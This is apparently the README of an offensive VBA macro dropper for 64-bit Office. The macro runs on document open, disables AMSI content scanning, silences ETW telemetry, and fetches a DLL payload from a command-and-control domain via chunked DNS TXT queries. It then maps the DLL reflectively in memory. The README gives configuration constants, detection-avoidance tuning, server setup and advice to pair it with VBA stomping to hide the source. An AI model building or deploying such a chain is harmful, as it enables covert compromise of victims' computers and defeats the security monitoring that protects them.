# Dropper — DNS (VBA)

The whole chain in one module, with the payload retrieved through DNS TXT
record queries. Paste into a standard module, set the config constants at the
top, and wire `Document_Open` (see `ThisDocument.txt`). 64-bit Office.

Two variants, per repo convention:

- `Dropper_DNS_Standalone.bas`: self-contained, paste and go
- `Dropper_DNS.bas`: same logic, reuses `WinAPI_Core.bas` for shared declares
  (`Sleep` and `lstrlenW` also come from `WinAPI_Core.bas` in this variant)
- Internal module names are neutral (`RunCtx` / `RunCtx_Standalone`), same
  convention as `ScanCtx` and `EvtCtx`.

## The chain

```
Document_Open
  -> stage 1: ScanCtx   runtime content-scan neutralization   (AmsiNeutralize)
  -> stage 2: EvtCtx    user-mode ETW silencing               (EtwSilence)
  -> stage 3: RefLoader DNS TXT fetch + manual map + DllMain  (ReflectiveLoader_DNS)
```

Stages 1 and 2 are the same verified code as in `Dropper_WinHTTP`, inlined.
Stage 3 is the same verified transport as `ReflectiveLoader_DNS`: `cnt.<C2_DOMAIN>`
holds the chunk count, `c<N>.<C2_DOMAIN>` holds base64 chunk N; the chunks are
concatenated and decoded with `CryptStringToBinaryW`. No file is written to
disk.

Both neutralizers arm before the transport runs, so the DNS traffic and
everything after it happens with scans redirected and user-mode telemetry
silent. Stage failures degrade rather than abort for stages 1-2; stage 3
failures abort. The report (`GetReport`) records `scan=...;etw=...;dll=...`.

## Config

```vba
Private Const C2_DOMAIN As String = "payload.example.com"
Private Const COUNT_LABEL As String = "cnt"
Private Const CHUNK_LABEL As String = "c"
Private Const QUERY_DELAY_MS As Long = 50
Private Const DNS_SERVER As String = "127.0.0.1"   ' custom resolver (empty = system default)
```

`QUERY_DELAY_MS` spaces the queries out to reduce burst detection; set 0 for
maximum speed. `DNS_SERVER` points `DnsQuery_W` at a custom resolver via an
`IP4_ARRAY`, bypassing the system resolver — empty string uses the default.

## Server-side

Same zone layout as `ReflectiveLoader_DNS`: run the dnslib-based server from
`../ReflectiveLoader_DNS/server.py` (serves `cnt.`/`c<N>.` TXT records,
default port 53) or an authoritative nameserver with the records described in
its README.

## Differences from the component modules

Same as `Dropper_WinHTTP`: no UI (`Run` returns True/False, `GetReport`
returns the state string), no disarm on document close (`DisarmAll` exists for
manual use), `DEV_LOG` for the self-test, and the `IMAGE_REL_BASED_HIGHLOW`
relocation fix over the original loader (adds in `LongPtr`, stores the low
dword — the original `CLng(delta And &HFFFFFFFF)` overflows in VBA when the
relocation delta has bit 31 set).

One hardening addition over the loader: the chunk-count TXT answer is checked
with `IsNumeric` before `CLng` — a hostile or malformed record fails closed to
`dll=fetch-failed` instead of raising a VBA runtime error that would surface a
dialog. The transport is fully quiet (no `Debug.Print`, no `MsgBox`).

## Limitations

Inherited from both components; see their READMEs. The short list: 64-bit
Office only; the ETW gate offsets are ntdll-build facts (rerun the functional
test per build); registrations created after arming are not silenced;
kernel-side telemetry (ETW-TI, callbacks, the minifilter) is untouched and
belongs to the payload. DNS specifics: slow (one query per ~200 chars of
base64), and high query volume may trigger DNS analytics.

## Usage

```vba
RunCtx_Standalone.Run        ' full chain; True when the DLL mapped and ran
RunCtx_Standalone.GetReport  ' scan=redirected;etw=silenced;dll=<hex base>
RunCtx_Standalone.DisarmAll  ' restore both neutralizers (payload stays mapped)
```

Pair with `vba-stomp` on the carrier document: the stomp kills the on-disk
source, the chain kills the runtime surfaces.
